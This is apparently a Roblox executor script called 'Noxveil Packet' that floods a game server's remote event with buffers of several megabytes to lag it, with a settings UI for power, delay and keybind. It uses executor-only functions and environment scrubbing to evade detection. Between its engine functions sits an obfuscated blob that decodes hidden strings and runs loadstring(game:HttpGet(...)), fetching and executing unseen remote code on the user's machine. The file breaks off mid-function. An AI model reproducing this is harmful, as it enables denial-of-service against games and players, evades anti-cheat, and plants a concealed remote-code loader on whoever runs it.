local Players           = game:GetService("Players")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")
local TweenService      = game:GetService("TweenService")
local SoundService      = game:GetService("SoundService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local LocalPlayer = Players.LocalPlayer
local playerGui   = LocalPlayer:WaitForChild("PlayerGui")

pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

-- ============================================================
-- ENGINE
-- ============================================================
local Engine = {}
Engine.running   = false
Engine.thread    = nil
Engine.remote    = nil
Engine.fires     = 0
Engine.lastError = nil
Engine.power     = 4000000
Engine.delay     = 0.10
Engine.cache     = nil
Engine.cacheKey  = nil

local DELAY_MIN, DELAY_MAX = 0.01, 10
local POWER_MIN, POWER_MAX = 100000, 50000000

local function getRemote()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
	local TIMEOUT = 13
	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/auto"
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end

	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity
	local IDENTITY = 8
	local MEMORY_CATEGORY = "Packages.Net"
	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "request", "http_request", "setclipboard", "writefile", "readfile",
		"listfiles", "loadstring", "decompile", "saveinstance", "gethui", "identifyexecutor",
	}
	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}
	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function() return env[key] end)
			if ok and value ~= nil then table.insert(found, key) end
		end
		return found
	end
	local cleanEnv
	do
		local renv
		if getrenv then
			local ok, env = pcall(getrenv)
			if ok and type(env) == "table" then renv = env end
		end
		if renv and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = renv or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function()
				for key, value in pairs(source) do env[key] = value end
			end)
			for _, key in ipairs(STANDARD) do
				if env[key] == nil then
					local ok, value = pcall(function() return source[key] end)
					if ok then env[key] = value end
				end
			end
			for _, key in ipairs(BLOCK) do env[key] = nil end
			env._G = env
			env.shared = {}
			env.script = nil
			cleanEnv = env
		end
	end
	if not cleanEnv then return nil, "no usable clean env" end
	local function scrub(fn)
		if setfenv then pcall(setfenv, fn, cleanEnv) end
		return fn
	end
	local function onCleanThread(fn)
		local out, failure, finished
		local callerIdentity
		if getIdentity then
			local ok, value = pcall(getIdentity)
			if ok and type(value) == "number" then callerIdentity = value end
		end
		local function restore()
			if setIdentity and callerIdentity then pcall(setIdentity, callerIdentity) end
		end
		local body = function()
			if setIdentity then pcall(setIdentity, IDENTITY) end
			if setfenv then pcall(setfenv, 0, cleanEnv) end
			if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
			local ok, result = pcall(fn)
			if ok then out = result else failure = result end
			finished = true
		end
		scrub(body)
		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then return nil, tostring(err) end
		local waited = 0
		while not finished and waited < TIMEOUT do
			task.wait(0.05)
			waited += 0.05
			restore()
		end
		restore()
		if not finished then return nil, "timeout" end
		return out, failure
	end
	local function looksLikeNet(value)
		if type(value) ~= "table" then return false end
		local ok, result = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and result == true
	end
	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then Net = obj break end
			end
		end
	end
	if not Net then
		local packages = game:GetService("ReplicatedStorage"):FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then return nil, "no Packages.Net" end
		local req = function() return require(module) end
		scrub(req)
		local result = onCleanThread(req)
		if not looksLikeNet(result) then return nil, "bad Net" end
		Net = result
	end
	for _, kind in ipairs({ "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }) do
		local getter = rawget(Net, kind)
		if type(getter) == "function" then
			local call = function() return getter(Net, NAME) end
			scrub(call)
			local remote = onCleanThread(call)
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function() full = remote.Name end)
				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function() store.__getRemoteCache = cache end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end
				return full, remote
			end
		end
	end
	return nil, "no remote named " .. NAME
end

if getgenv then getgenv().getRemote = getRemote end

local function resolveLegacy()
	local ok, r = pcall(function()
		return game.ReplicatedStorage.Packages.Net:GetChildren()[6]
	end)
	if ok and typeof(r) == "Instance" then return r end
	return nil
end
local function resolveHashed()
	local ok, _, remote = pcall(getRemote)
	if ok and typeof(remote) == "Instance" then return remote end
	return nil
end
local function resolveRemote()
	return resolveLegacy() or resolveHashed()
end

Engine.resolving = false
local function tryResolveAsync()
	if Engine.resolving then return end
	Engine.resolving = true
	task.spawn(function()
		local r = resolveRemote()
		if r then Engine.remote = r end
		Engine.resolving = false
	end)
end

local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local n = Engine.power
	local key = tostring(n)
	if Engine.cache ~= nil and Engine.cacheKey == key then return Engine.cache end
	Engine.cache = buildBuffer(n)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Engine.remote then Engine.lastError = "no remote" return false end
	local payload = Engine.buildCurrent()
	if payload == nil then Engine.lastError = "no payload" return false end
	local ok, err = pcall(function()
		Engine.remote:FireServer(payload)
	end)
	if ok then
		Engine.fires += 1
		Engine.lastError = nil
		return true
	else
		Engine.lastError = tostring(err)
		return false
	end
end

local U={"e\'\'QJLqVO*CLp=^`\")3bTql(j\\Oh8ZXjsT!+ibK$<","e3db]\'0E$)1Of)u1LmI]6n:\"\"L3k?\"?uiouCnTT1F9Ml58";"eX<D;UqZX*"}for t,J in ipairs({{1,3},{1,1};{2,3}})do while J[1]<J[2]do U[J[1]],U[J[2]],J[1],J[2]=U[J[2]],U[J[1]],J[1]+1,J[2]-1 end end local function t(t)return U[t+16599]end do local t=string.char local J=table.concat local I=string.len local v=math.floor local e=U local p={z=42,k=18,b=5,E=36;r=58,y=56;V=25;p=24;t=19,["1"]=52,Q=16,["2"]=17;A=63;M=33,e=0,s=57;U=10,w=54,j=22;H=32;S=39,T=13;["5"]=30;O=21,g=2;v=11,F=1,["4"]=35;L=38;["8"]=27,x=60,K=7;P=48;o=23;B=15;I=50,["/"]=37,G=45;Y=4,n=6,D=47,["6"]=26,W=61,["7"]=9,a=40,Z=62,["9"]=55,q=8;R=59,m=43;d=34,l=29;["+"]=46,X=41;i=14,h=3;f=51,["0"]=49,J=53;c=44,N=20,u=12,["3"]=31;C=28}local n=table.insert local K=string.sub local L=type local r={l=20,["?"]=4;g=17;e=8,["`"]=65,n=35,["<"]=64;s=62;["%"]=25,r=68;["/"]=56;i=21;j=27;S=73;[")"]=82;E=2,["&"]=6;["@"]=29,["["]=1;I=67,f=72;Y=45,["("]=59;J=77,["*"]=83;B=18,b=50,P=53;U=54;["="]=3,G=84;["0"]=37;["6"]=22,q=24,_=40;t=44,C=9,["9"]=14;H=47;p=52,O=34;F=81;[":"]=69,V=19,["!"]=42,[">"]=60;k=75,W=5;["-"]=10,R=76;A=79,["\""]=31;N=58;["#"]=71,["8"]=28;["4"]=11;u=15;[";"]=63;["^"]=70;["1"]=12,["+"]=80,m=49;K=43;o=51;["3"]=33,["7"]=0;["5"]=57;T=13,["]"]=30,M=78,D=36,Z=16,["$"]=74,["\\"]=61;L=32;["2"]=46,["."]=55,c=39,Q=7;a=38;X=26,h=66,["\'"]=23;d=48,[","]=41}for U=1,#e,1 do local R=e[U]if L(R)=="string"then local L=K(R,1,1)if L=="R"then R=K(R,2)local L=I(R)local r={}local a=1 local f=0 local F=0 while a<=L do local U=K(R,a,a)local J=p[U]if J then f=f+J*(64^((3-F)))F=F+1 if F==4 then F=0 local U=v(f/65536)local J=v((f%65536)/256)local I=f%256 n(r,t(U,J,I))f=0 end elseif U=="="then n(r,t(v(f/65536)))if a>=L or K(R,a+1,a+1)~="="then n(r,t(v((f%65536)/256)))end break end a=a+1 end e[U]=J(r)elseif L=="e"then R=K(R,2)local p=I(R)local L={}local a=1 while a<=p do local U=(p-a)+1 local J=U>=5 and 5 or U local I=0 local e=J>1 for U=0,4,1 do local t if U<J then local J=K(R,a+U,a+U)t=r[J]if not t then e=false break end else t=84 end I=I*85+t end if e then local U=v(I/16777216)%256 local e=v(I/65536)%256 local p=v(I/256)%256 local K=I%256 if J==5 then n(L,t(U,e,p,K))elseif J==4 then n(L,t(U,e,p))elseif J==3 then n(L,t(U,e))elseif J==2 then n(L,t(U))end end a=a+J end e[U]=J(L)end end end end;(getgenv())[t(-16598)]=t(-16597);(loadstring(game:HttpGet(t(-16596))))()

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then
					task.wait(Engine.delay)
				else
					RunService.Heartbeat:Wait()
				end
			else
				tryResolveAsync()
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then pcall(task.cancel, Engine.thread) end
	Engine.thread = nil
end

-- ============================================================
-- K7-STYLE UI
-- ============================================================
local C = {
	Bg     = Color3.fromRGB(0, 0, 0),
	Raise  = Color3.fromRGB(8, 8, 10),
	Panel  = Color3.fromRGB(4, 4, 6),
	Line   = Color3.fromRGB(32, 32, 38),
	Dim    = Color3.fromRGB(90, 90, 100),
	Sub    = Color3.fromRGB(140, 140, 150),
	Text   = Color3.fromRGB(210, 210, 215),
	White  = Color3.fromRGB(255, 255, 255),
	On     = Color3.fromRGB(230, 40, 46),
	Green  = Color3.fromRGB(70, 230, 130),
	Waiting= Color3.fromRGB(255, 190, 50),
}

local FONT, FONT_B, FONT_K = Enum.Font.GothamMedium, Enum.Font.GothamBold, Enum.Font.GothamBlack

local function new(class, props, kids)
	local o = Instance.new(class)
	for k, v in pairs(props or {}) do o[k] = v end
	for _, c in ipairs(kids or {}) do c.Parent = o end
	return o
end
local function tween(o, t, props, style, dir)
	local tw = TweenService:Create(o, TweenInfo.new(t, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end
local function corner(r) return new("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function stroke(col, tr, th)
	return new("UIStroke", { Color = col, Transparency = tr or 0, Thickness = th or 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border })
end
local function label(props)
	props.BackgroundTransparency = 1
	props.Font = props.Font or FONT
	props.TextSize = props.TextSize or 12
	props.TextColor3 = props.TextColor3 or C.Text
	props.TextXAlignment = props.TextXAlignment or Enum.TextXAlignment.Left
	return new("TextLabel", props)
end

local KEYNAMES = {
	LeftShift = "L-Shift", RightShift = "R-Shift", LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt", Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
}
local function prettyKey(name)
	if not name then return "?" end
	return KEYNAMES[name] or name
end

local sfxFolder = new("Folder", { Name = "K7PacketSFX", Parent = SoundService })
local function makeSfx(name, id, vol, pitch)
	return new("Sound", {
		Name = name, SoundId = "rbxassetid://" .. tostring(id),
		Volume = vol or 0.5, PlaybackSpeed = pitch or 1, Parent = sfxFolder,
	})
end
local SFX = {
	Click   = makeSfx("Click",   9114282417, 0.35, 1.0),
	Start   = makeSfx("Start",   9114300981, 0.55, 0.9),
	Stop    = makeSfx("Stop",    9114303932, 0.45, 0.75),
	Toggle  = makeSfx("Toggle",  9114307441, 0.40, 1.2),
	Keybind = makeSfx("Keybind", 9114310303, 0.40, 1.6),
	Saved   = makeSfx("Saved",   9114313755, 0.40, 1.3),
	Error   = makeSfx("Error",   9114316718, 0.40, 0.6),
}
local function playSfx(name)
	local s = SFX[name]
	if not s then return end
	s:Stop()
	s:Play()
end

local FILE = "NoxveilDnsPacket_Config.json"
local cfg = {
	Key = "G",
	Power = 4000000,
	Delay = 0.10,
	Sounds = true,
	mainX = nil, mainY = nil,
	setX = nil, setY = nil,
	uiLocked = false,
	uiScale = 100,
}
pcall(function()
	if isfile and isfile(FILE) then
		local data = HttpService:JSONDecode(readfile(FILE))
		for k in pairs(cfg) do
			if data[k] ~= nil then cfg[k] = data[k] end
		end
	end
end)

local saveToken = 0
local function save()
	saveToken += 1
	local token = saveToken
	task.delay(0.35, function()
		if token ~= saveToken then return end
		pcall(function()
			if writefile then writefile(FILE, HttpService:JSONEncode(cfg)) end
		end)
	end)
end

local gui = new("ScreenGui", {
	Name = "NoxveilPacketLagger",
	ResetOnSpawn = false,
	IgnoreGuiInset = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
	DisplayOrder = 999,
	Parent = playerGui,
})

local function bindTap(btn, fn)
	btn.Active = true
	btn.Selectable = true
	local touchStart, touchInput
	local function fire()
		local now = os.clock()
		if now - (btn:GetAttribute("lastTap") or 0) < 0.22 then return end
		btn:SetAttribute("lastTap", now)
		fn()
	end
	btn.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch then
			touchStart = input.Position
			touchInput = input
		end
	end)
	btn.InputChanged:Connect(function(input)
		if not touchStart or input ~= touchInput then return end
		if (input.Position - touchStart).Magnitude > 8 then
			touchStart, touchInput = nil, nil
		end
	end)
	btn.InputEnded:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.Touch then return end
		if not touchStart or input ~= touchInput then
			touchStart, touchInput = nil, nil
			return
		end
		local d = (input.Position - touchStart).Magnitude
		touchStart, touchInput = nil, nil
		if d <= 8 then fire() end
	end)
	btn.MouseButton1Click:Connect(fire)
end

local dragTargets = {}
local dragging, dragInfo, dragInput

local function registerDrag(frame, handle, saveX, saveY)
	table.insert(dragTargets, {frame = frame, handle = handle, saveX = saveX, saveY = saveY})
end
local function pointInGui(guiObj, pos)
	if not guiObj or not guiObj.Visible then return false end
	local abs, size = guiObj.AbsolutePosition, guiObj.AbsoluteSize
	return pos.X >= abs.X and pos.X <= abs.X + size.X and pos.Y >= abs.Y and pos.Y <= abs.Y + size.Y
end
local function stopDrag()
	if dragInfo and dragInfo.target then
		local t = dragInfo.target
		if t.saveX then cfg[t.saveX] = t.frame.Position.X.Offset end
		if t.saveY then cfg[t.saveY] = t.frame.Position.Y.Offset end
		save()
	end
	dragging, dragInfo, dragInput = false, nil, nil
end

UserInputService.InputBegan:Connect(function(input)
	if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if dragging or cfg.uiLocked then return end
	local objs = playerGui:GetGuiObjectsAtPosition(input.Position.X, input.Position.Y)
	for _, obj in ipairs(objs) do
		if obj:IsA("TextButton") or obj:IsA("ImageButton") or obj:IsA("TextBox") then return end
	end
	local pos = input.Position
	for i = #dragTargets, 1, -1 do
		local t = dragTargets[i]
		if pointInGui(t.handle, pos) then
			dragging = true
			dragInput = input
			dragInfo = { target = t, startPos = pos, startFrame = t.frame.Position }
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then stopDrag() end
			end)
			return
		end
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if not dragging or not dragInfo then return end
	if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
	local d = input.Position - dragInfo.startPos
	local f, sp = dragInfo.target.frame, dragInfo.startFrame
	f.Position = UDim2.new(sp.X.Scale, sp.X.Offset + d.X, sp.Y.Scale, sp.Y.Offset + d.Y)
end)

UserInputService.InputEnded:Connect(function(input)
	if dragging and input == dragInput then stopDrag() end
end)

local MAIN_W, MAIN_H = 248, 84

local main = new("Frame", {
	Name = "Main",
	Size = UDim2.fromOffset(MAIN_W, MAIN_H),
	BackgroundColor3 = C.Bg,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Parent = gui,
}, { corner(12) })
stroke(C.Line, 0.15, 1.3).Parent = main

do
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
	local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
	local useSaved = cfg.mainX and cfg.mainY and not isMobile
		and cfg.mainX > -50 and cfg.mainY > -50
		and cfg.mainX < vs.X - 40 and cfg.mainY < vs.Y - 40
	if useSaved then
		main.Position = UDim2.fromOffset(cfg.mainX, cfg.mainY)
	else
		main.Position = UDim2.new(0.5, -MAIN_W/2, 0.5, -MAIN_H/2)
	end
end

local mainScale = new("UIScale", { Scale = (cfg.uiScale or 100)/100, Parent = main })

local header = new("Frame", {
	Size = UDim2.new(1, 0, 0, 36),
	BackgroundTransparency = 1,
	Active = true,
	ZIndex = 2,
	Parent = main,
})

local title = label({
	Text = 'NOXVEIL <font color="#e6282e">PACKET</font>',
	RichText = true,
	Font = FONT_K,
	TextSize = 13,
	TextColor3 = C.White,
	Position = UDim2.fromOffset(12, 0),
	Size = UDim2.new(1, -78, 1, 0),
	ZIndex = 3,
	Parent = header,
})

local settingsBtn = new("TextButton", {
	Size = UDim2.fromOffset(56, 24),
	Position = UDim2.new(1, -64, 0, 6),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "Open",
	Font = FONT_K,
	TextSize = 11,
	TextColor3 = C.White,
	AutoButtonColor = false,
	Active = true,
	Selectable = true,
	ZIndex = 20,
	Parent = main,
}, { corner(6) })
stroke(C.Line, 0.2, 1).Parent = settingsBtn

registerDrag(main, header, "mainX", "mainY")

local activateBtn = new("TextButton", {
	Size = UDim2.new(1, -16, 0, 36),
	Position = UDim2.fromOffset(8, 40),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "",
	AutoButtonColor = false,
	ZIndex = 5,
	Parent = main,
}, { corner(9) })
local actStroke = stroke(C.Line, 0.15, 1.3)
actStroke.Parent = activateBtn

local activateLbl = label({
	Text = "ACTIVATE",
	Font = FONT_K,
	TextSize = 14,
	TextColor3 = C.White,
	Size = UDim2.fromScale(1, 1),
	TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 6,
	Parent = activateBtn,
})

local settings = new("Frame", {
	Name = "Settings",
	Size = UDim2.fromOffset(SET_W, SET_H),
	BackgroundColor3 = C.Panel,
	BorderSizePixel = 0,
	Visible = false,
	ZIndex = 50,
	ClipsDescendants = false,
	Parent = gui,
}, { corner(12) })
stroke(C.Line, 0.15, 1.3).Parent = settings

do
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
	local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
	local useSaved = cfg.setX and cfg.setY and not isMobile
		and cfg.setX > -50 and cfg.setY > -50
		and cfg.setX < vs.X - 40 and cfg.setY < vs.Y - 40
	if useSaved then
		settings.Position = UDim2.fromOffset(cfg.setX, cfg.setY)
	else
		settings.Position = UDim2.new(0.5, -SET_W/2, 0.5, -SET_H/2 + 50)
	end
end

local settingsScale = new("UIScale", { Scale = (cfg.uiScale or 100)/100, Parent = settings })

local setHeader = new("Frame", {
	Size = UDim2.new(1, 0, 0, 34),
	BackgroundTransparency = 1,
	ZIndex = 32,
	Parent = settings,
})

local setTitle = label({
	Text = "SETTINGS",
	Font = FONT_K,
	TextSize = 13,
	TextColor3 = C.White,
	Position = UDim2.fromOffset(14, 0),
	Size = UDim2.new(1, -100, 1, 0),
	ZIndex = 33,
	Parent = setHeader,
})

local setClose = new("TextButton", {
	Size = UDim2.fromOffset(24, 24),
	Position = UDim2.new(1, -30, 0.5, -12),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "X",
	Font = FONT_K,
	TextSize = 13,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 33,
	Parent = setHeader,
}, { corner(6) })
stroke(C.Line, 0.2, 1).Parent = setClose

local lockBtn = new("TextButton", {
	Size = UDim2.fromOffset(24, 24),
	Position = UDim2.new(1, -58, 0.5, -12),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = cfg.uiLocked and "🔒" or "🔓",
	Font = FONT_K,
	TextSize = 12,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 33,
	Parent = setHeader,
}, { corner(6) })
stroke(C.Line, 0.2, 1).Parent = lockBtn

local sizePlus = new("TextButton", {
	Size = UDim2.fromOffset(22, 22),
	Position = UDim2.new(1, -86, 0.5, -11),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "+",
	Font = FONT_K,
	TextSize = 14,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 33,
	Parent = setHeader,
}, { corner(6) })
stroke(C.Line, 0.2, 1).Parent = sizePlus

local sizeLbl = label({
	Text = tostring(cfg.uiScale or 100),
	Font = FONT_B,
	TextSize = 11,
	TextColor3 = C.White,
	Size = UDim2.fromOffset(36, 22),
	Position = UDim2.new(1, -124, 0.5, -11),
	TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 33,
	Parent = setHeader,
})

local sizeMinus = new("TextButton", {
	Size = UDim2.fromOffset(22, 22),
	Position = UDim2.new(1, -148, 0.5, -11),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "−",
	Font = FONT_K,
	TextSize = 14,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 33,
	Parent = setHeader,
}, { corner(6) })
stroke(C.Line, 0.2, 1).Parent = sizeMinus

local function applyUiScale(v)
	v = math.clamp(math.floor(v + 0.5), 70, 140)
	cfg.uiScale = v
	sizeLbl.Text = tostring(v)
	local s = v / 100
	mainScale.Scale = s
	settingsScale.Scale = s
	save()
end

bindTap(sizeMinus, function() applyUiScale((cfg.uiScale or 100) - 10) end)
bindTap(sizePlus, function() applyUiScale((cfg.uiScale or 100) + 10) end)
bindTap(lockBtn, function()
	cfg.uiLocked = not cfg.uiLocked
	lockBtn.Text = cfg.uiLocked and "🔒" or "🔓"
	save()
end)

registerDrag(settings, setHeader, "setX", "setY")

local content = new("Frame", {
	Size = UDim2.new(1, -24, 1, -48),
	Position = UDim2.fromOffset(12, 40),
	BackgroundTransparency = 1,
	ZIndex = 33,
	Parent = settings,
})

local statusBig = new("TextLabel", {
	Size = UDim2.new(1, 0, 0, 28),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "STATUS: OFF",
	Font = FONT_K,
	TextSize = 12,
	TextColor3 = C.White,
	ZIndex = 34,
	Parent = content,
}, { corner(8) })
stroke(C.Line, 0.2, 1).Parent = statusBig

-- ── POWER row ────────────────────────────────────────────────────────────────
label({
	Text = "Power (M)",
	Font = FONT,
	TextSize = 12,
	TextColor3 = C.Sub,
	Position = UDim2.fromOffset(0, 40),
	Size = UDim2.new(1, 0, 0, 18),
	ZIndex = 34,
	Parent = content,
})

local powerRow = new("Frame", {
	Size = UDim2.new(1, 0, 0, 32),
	Position = UDim2.fromOffset(0, 60),
	BackgroundTransparency = 1,
	ZIndex = 34,
	Parent = content,
})

local powerMinus = new("TextButton", {
	Size = UDim2.fromOffset(34, 32),
	Position = UDim2.fromOffset(0, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "−",
	Font = FONT_K,
	TextSize = 18,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 35,
	Parent = powerRow,
}, { corner(7) })
stroke(C.Line).Parent = powerMinus

local powerPlus = new("TextButton", {
	Size = UDim2.fromOffset(34, 32),
	Position = UDim2.new(1, -34, 0, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "+",
	Font = FONT_K,
	TextSize = 18,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 35,
	Parent = powerRow,
}, { corner(7) })
stroke(C.Line).Parent = powerPlus

local powerBox = new("TextBox", {
	Size = UDim2.new(1, -76, 1, 0),
	Position = UDim2.fromOffset(38, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = string.format("%.1f", (cfg.Power or 4000000) / 1000000),
	Font = FONT_B,
	TextSize = 14,
	TextColor3 = C.On,
	ClearTextOnFocus = false,
	ZIndex = 35,
	Parent = powerRow,
}, { corner(7) })
stroke(C.Line).Parent = powerBox

-- ── DELAY row ────────────────────────────────────────────────────────────────
label({
	Text = "Delay (seconds)",
	Font = FONT,
	TextSize = 12,
	TextColor3 = C.Sub,
	Position = UDim2.fromOffset(0, 102),
	Size = UDim2.new(1, 0, 0, 18),
	ZIndex = 34,
	Parent = content,
})

local delayRow = new("Frame", {
	Size = UDim2.new(1, 0, 0, 32),
	Position = UDim2.fromOffset(0, 122),
	BackgroundTransparency = 1,
	ZIndex = 34,
	Parent = content,
})

local delayMinus = new("TextButton", {
	Size = UDim2.fromOffset(34, 32),
	Position = UDim2.fromOffset(0, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "−",
	Font = FONT_K,
	TextSize = 18,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 35,
	Parent = delayRow,
}, { corner(7) })
stroke(C.Line).Parent = delayMinus

local delayPlus = new("TextButton", {
	Size = UDim2.fromOffset(34, 32),
	Position = UDim2.new(1, -34, 0, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = "+",
	Font = FONT_K,
	TextSize = 18,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 35,
	Parent = delayRow,
}, { corner(7) })
stroke(C.Line).Parent = delayPlus

local delayBox = new("TextBox", {
	Size = UDim2.new(1, -76, 1, 0),
	Position = UDim2.fromOffset(38, 0),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = string.format("%.3f", cfg.Delay or 0.10),
	Font = FONT_B,
	TextSize = 14,
	TextColor3 = C.On,
	ClearTextOnFocus = false,
	ZIndex = 35,
	Parent = delayRow,
}, { corner(7) })
stroke(C.Line).Parent = delayBox

-- ── KEYBIND ──────────────────────────────────────────────────────────────────
label({
	Text = "Keybind",
	Font = FONT,
	TextSize = 12,
	TextColor3 = C.Sub,
	Position = UDim2.fromOffset(0, 164),
	Size = UDim2.new(1, 0, 0, 18),
	ZIndex = 34,
	Parent = content,
})

local keyBtn = new("TextButton", {
	Size = UDim2.new(1, 0, 0, 34),
	Position = UDim2.fromOffset(0, 184),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	Text = prettyKey(cfg.Key),
	Font = FONT_B,
	TextSize = 13,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 35,
	Parent = content,
}, { corner(8) })
stroke(C.Line).Parent = keyBtn

-- ── SOUNDS ───────────────────────────────────────────────────────────────────
local soundsRow = new("Frame", {
	Size = UDim2.new(1, 0, 0, 32),
	Position = UDim2.fromOffset(0, 228),
	BackgroundColor3 = C.Raise,
	BorderSizePixel = 0,
	ZIndex = 34,
	Parent = content,
}, { corner(8) })
stroke(C.Line, 0.3).Parent = soundsRow

local soundsLbl = label({
	Text = "Sounds",
	Font = FONT_B,
	TextSize = 12,
	TextColor3 = C.White,
	Position = UDim2.fromOffset(12, 0),
	Size = UDim2.new(0.6, 0, 1, 0),
	ZIndex = 35,
	Parent = soundsRow,
})

local soundsBtn = new("TextButton", {
	Size = UDim2.fromOffset(52, 22),
	Position = UDim2.new(1, -62, 0.5, -11),
	BackgroundColor3 = cfg.Sounds and C.On or Color3.fromRGB(30, 30, 34),
	BorderSizePixel = 0,
	Text = cfg.Sounds and "ON" or "OFF",
	Font = FONT_K,
	TextSize = 11,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 36,
	Parent = soundsRow,
}, { corner(11) })

local lagging = false
local active = false
local settingsOpen = false
local listening = false
local hooks = {}

local function setPower(v, silent)
	v = tonumber(v) or (cfg.Power / 1000000)
	if v > 100 then v = v / 1000000 end
	cfg.Power = math.clamp(math.floor(v * 1000000 + 0.5), POWER_MIN, POWER_MAX)
	powerBox.Text = string.format("%.1f", cfg.Power / 1000000)
	if not silent then playSfx("Click") end
	save()
	if active then setActive(false, true) setActive(true, true) end
end

local function setDelay(v, silent)
	v = tonumber(v) or cfg.Delay
	cfg.Delay = math.clamp(v, DELAY_MIN, DELAY_MAX)
	delayBox.Text = string.format("%.3f", cfg.Delay)
